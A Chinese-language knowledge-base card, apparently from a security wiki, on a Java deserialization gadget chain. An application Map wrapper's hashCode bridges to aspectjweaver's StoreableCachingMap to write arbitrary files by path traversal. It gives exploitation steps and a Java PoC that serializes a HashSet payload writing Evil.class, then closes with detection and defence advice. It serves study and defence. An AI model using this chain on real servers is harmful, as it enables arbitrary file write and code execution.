---
id: web-java-deser-app-map-entry-hashcode-aspectj-storeablecachingmap-file-write
title: 业务 Map.Entry.hashCode 桥接 aspectjweaver StoreableCachingMap：HashSet 反序列化任意文件写（构造期临时改 hashCode 防提前落盘）
type: scenario
domain: web
path: web/java/deserialization
technique: app-map-entry-hashcode-aspectj-storeablecachingmap-file-write
tags:
- java
- deserialization
- aspectj
- storeablecachingmap
- hashset
- hashcode
- arbitrary-file-write
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V929
  verified_at: '2026-11-17T21:53:18+08:00'
  notes: '已对照原文全文与全部25张图核对：链 HashSet.readObject→HashMap.put→HashMap.hash→DataMap$Entry.hashCode→getValue→DataMap.get→StoreableCachingMap.put→writeToPath→FileOutputStream.write 与原文 PoC 注释、图17-22 源码一致；构造期把 Entry.hashCode 临时改为 return 1（图23）再恢复（图24）的防提前落盘细节成立，理由（避免 entry.value/DataMap.values 被构造期 put 污染导致目标端不再触发 get）与源码逻辑一致；图25 证实 ../ 穿越把 aaaaaaa.class 写至 D: 根目录。核对中修正两处：StoreableCachingMap 构造器参数名改为 (String folder, int storingTimer)，PoC 中 Entry 类名补全为 checker.DataMap$Entry（与原文一致）。dedup：与 web-java-deser-aspectjweaver-hashset-lazymap-storeablecachingmap-file-write（TiedMapEntry/LazyMap/CC 依赖、反射改 HashSet 内部结构）、web-java-deserialization-app-readobject-controlled-put-aspectj-file-write（readObject 直接可控 put）、web-java-deser-aspectjweaver-bave-lazymap-storeablecachingmap-file-write（CC5 toString 桥）均非同一条链，属业务类桥接变体，保留独立卡成立；dup-scan.json 无本卡 pair。原文未给受影响版本（aspectjweaver 仅为题目依赖），未设 affected_versions。未在本机复跑 PoC；writeToPath 的 folder+separator+key 细节依据 aspectjweaver 已知实现与既有 verified 卡，原文图未直接展示该行。'
url: /docs/web/java/deserialization/web-java-deser-app-map-entry-hashcode-aspectj-storeablecachingmap-file-write/
draft: false
kb_aliases:
- DataMap$Entry hashCode 文件写
- 业务 Map 包装类 hashCode gadget
- HashSet 反序列化写文件
- StoreableCachingMap 业务桥接链
---

## 一句话结论

当应用自带一个 Map 包装类（示例为 `DataMap`），其内部 `Entry.hashCode()` 会调用 `getValue()→DataMap.get()`，而 `DataMap.get()` 在缓存未命中时把 `(key, value)` 委托给一个由反序列化流指定的 `Map` 执行 `put`，且该 `Map` 被换成 aspectjweaver 的 `SimpleCache$StoreableCachingMap` 时，`HashSet.readObject → HashMap.put → HashMap.hash → Entry.hashCode → … → StoreableCachingMap.put → writeToPath` 这条链会让目标在反序列化阶段把攻击者指定的字节写到 `folder/../.../文件名`，即任意路径文件写；构造 payload 时必须把 `Entry.hashCode` 临时改成 `return 1`（或等价地在序列化图上绕过），否则本地 `HashSet.add` 就会提前触发写盘并污染待序列化的对象状态。

## 原理

- **HashSet 反序列化必然触发元素 hashCode**：`HashSet.readObject` 逐条读取元素后执行 `map.put(e, PRESENT)`；`HashMap.put` 先计算 `HashMap.hash(key)`（`key.hashCode() ^ (h >>> 16)`），因此流中元素的 `hashCode` 在反序列化阶段被调用。这是把任意“hashCode 里带逻辑”的业务类变成 gadget 入口的通用触发器。
- **业务 Entry 的 hashCode 是可控的间接 get/put**：示例 `DataMap$Entry.hashCode()` 为 `DataMap.hash(getKey()) ^ DataMap.hash(getValue())`；`getValue()` 在 `value == null` 时调用外部类 `DataMap.get(key)`。
- **包装类的 get 把 put 委托给外部传入的 Map**：`DataMap.get(key)` 先查 `values`，未命中时从 `wrapperMap` 取出 value，再执行 `values.put(key, value)`。`values`/`wrapperMap` 均由构造参数决定，攻击者可以在序列化流里把 `values` 指定为任意 `Map` 实现（示例传 `(Map) simpleCache`），`wrapperMap` 指定为 `文件名 → 文件字节`。
- **sink 是 aspectjweaver 的缓存 Map**：`SimpleCache$StoreableCachingMap.put(key, value)` 将 value 当作 `byte[]`，与常量 `SAME_BYTES` 不同则执行 `writeToPath((String) key, bytes)`，最终 `new FileOutputStream(folder + File.separator + key).write(bytes)`；`key` 不做路径规范化，可以带 `../` 穿越，`folder` 是构造时传入的基目录（示例 `.`）。
- **完整链**：`HashSet.readObject() → HashMap.put() → HashMap.hash() → DataMap$Entry.hashCode() → DataMap$Entry.getValue() → DataMap.get() → SimpleCache$StoreableCachingMap.put() → writeToPath() → FileOutputStream.write()`。整条链不需要 commons-collections，只要应用存在这种“hashCode→委托 get→委托 put”的包装类，且 classpath 有 aspectjweaver。
- **为什么构造期必须改 hashCode**：`new HashSet(1); set.add(entry)` 在生成 payload 的机器上就会走同一条链——先把文件写到本地、同时把 `entry.value` 和 `DataMap.values` 填充/改写，导致序列化出来的图中 `value` 不再是 `null`、`values` 已含缓存，目标端 `getValue()` 不再触发 `DataMap.get()`，链在目标端失效。把 `Entry.hashCode` 临时编译成 `return 1;` 后执行 `add` 与 `writeObject`，此时 `HashMap.hash` 只得到常量 1，不触发链；序列化完成后再把源码改回原实现，目标端反序列化时执行的就是原始的 hashCode。等价做法是用字节码/反射直接改写集合内部结构（参见 ysoserial AspectJWeaver 链对 `HashSet.map/HashMap.table/Node.key` 的替换），目的相同：让序列化流里保留“value 为 null、values 为空”的初始状态，同时不经过业务 `put`。
- **为什么最终危害成立**：写文件的目标路径完全由 `folder`（构造参数）与 `key`（`../` 穿越）决定；示例用连续 `../` 把 `aaaaaaa.class` 写到磁盘根目录，落盘位置可进一步指向 Web 目录、classpath、配置目录或计划任务脚本目录，完成从“反序列化”到“任意文件写→代码执行”的跃迁。

## 触发条件

- 存在接受任意序列化字节的反序列化入口（`ObjectInputStream.readObject`、二次反序列化等）。
- 应用自带类似 `DataMap/DataMap$Entry` 的 Map 包装类：`Entry.hashCode()` 或 `equals()` 会调用 `getValue()`/`get()`，且 `get()` 把数据 `put` 进一个可由流控制的 Map 字段。
- 该 Map 字段可以是任意 `Map` 实现（未做实现类白名单/`instanceof` 校验），攻击者能把 `SimpleCache$StoreableCachingMap` 实例序列化进去。
- classpath 存在提供 `SimpleCache$StoreableCachingMap` 的 aspectjweaver，且构造器 `(String folder, int storingTimer)` 可反射访问。
- 目标进程对写入目录有权限。

## 利用步骤

1. 审计反序列化可达的业务类，找“hashCode/equals → getValue → Map.get → Map.put”的委托结构，确认 Map 字段无类型校验。
2. 反射获取 `org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap` 构造器，`setAccessible(true)` 后以 `(".", 12)` 实例化，作为包装类的缓存 Map。
3. 构造 `wrapperMap`：`key` 为带 `../` 的目标路径，`value` 为待写入的文件字节。
4. 用 `wrapperMap` 与 `StoreableCachingMap` 实例构造业务包装类，再用其内部 `Entry` 构造器（私有内部类，反射 `newInstance(dataMap, key)`）生成 Entry。
5. 把 `Entry.hashCode()` 临时改为 `return 1;` 后重新编译；`HashSet(1).add(entry)` 并 `writeObject` 生成 payload；再把源码改回原 hashCode（目标端反序列化时使用原始实现）。
6. 将 payload 投递到反序列化入口；目标端 `HashSet.readObject` 触发链，文件写入 `folder/../.../key`。
7. 验证：检查目标目录出现写入文件；若目标是 Web 容器，可将路径指向可执行 Web 目录/classpath 后访问或等待加载。

## PoC

```java
// 生成端关键构造（以示例业务类 checker.DataMap/checker.DataMap$Entry 为例，未在本机复跑）
byte[] content = Files.readAllBytes(Paths.get("Evil.class"));
String fileName = "../../../../../../../../../../../../../../aaaaaaa.class";

Constructor<?> c = Class.forName("org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap")
        .getDeclaredConstructors()[0];
c.setAccessible(true);
Map<String, byte[]> wrapperMap = new HashMap<>();
wrapperMap.put(fileName, content);
Object simpleCache = c.newInstance(".", 12);          // folder 基目录

Object dataMap = new DataMap(wrapperMap, (Map) simpleCache); // values 字段 = StoreableCachingMap

Constructor<?> ec = Class.forName("checker.DataMap$Entry").getDeclaredConstructors()[0];
ec.setAccessible(true);
Object entry = ec.newInstance(dataMap, fileName);

HashSet<Object> set = new HashSet<>(1);
set.add(entry);                                       // 需在 Entry.hashCode 已临时改为 return 1 时执行
try (ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("payload.bin"))) {
    oos.writeObject(set);
}
// 之后恢复 Entry.hashCode 原实现，目标端 readObject(payload) 时自动写文件
```

## 变体与关联

- [[web-java-deser-aspectjweaver-hashset-lazymap-storeablecachingmap-file-write]]：同一 `StoreableCachingMap` sink 与 `HashSet` 触发点，但桥用的是 commons-collections 的 `TiedMapEntry/LazyMap/ConstantTransformer`；本卡桥用的是业务包装类的 `hashCode→get→put`，不需要 commons-collections，依赖面不同。
- [[web-java-deserialization-app-readobject-controlled-put-aspectj-file-write]]：同 sink，但入口是应用 `readObject` 里的直接 `map.put(name, bytes)`；本卡的入口是反序列化 HashSet 时由 `HashMap.hash` 触发的 `hashCode`。
- [[web-java-deser-fury-priorityqueue-aspectj-jre-jar-write-rce]]：同 sink，触发换成 `PriorityQueue + TransformingComparator`。
- 变体：触发集合可换成 `HashMap.readObject`（同样在 `hash(key)` 时调用 hashCode）；业务桥可换成 `equals()→get()`、`toString()→get()` 等任何在反序列化路径上自动被调用的方法；sink 可换成其他 `put` 即写盘的 Map 实现。
- 边界：业务包装类没有“hashCode→get→put”委托、`values` 字段被固定实现或白名单校验、aspectjweaver 被移除/被 JEP 290 过滤、目标目录不可写时链不成立。

## 检测与防御

- 修复：`readObject`/`hashCode`/`equals` 中不要信任流内对象的实现类型，委托 Map 字段固定为安全的 `HashMap` 并做 `instanceof` 校验；反序列化后统一交由 JEP 290 `ObjectInputFilter` 处理。
- 依赖治理：classpath 移除不必要的 aspectjweaver；无法移除时在过滤器里禁止 `org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap` 与业务包装类出现在反序列化流中，或限制流中只允许白名单类。
- 运行权限：应用进程不可写自身 classpath、Web 目录、配置/计划任务目录；容器根文件系统只读。
- 检测：反序列化流量中出现 `SimpleCache$StoreableCachingMap`、业务包装类与 `HashSet` 组合；进程在反序列化请求后立即写出 `.class/.jsp/.jar` 或修改配置；监控包含 `..` 的 `FileOutputStream` 打开路径。
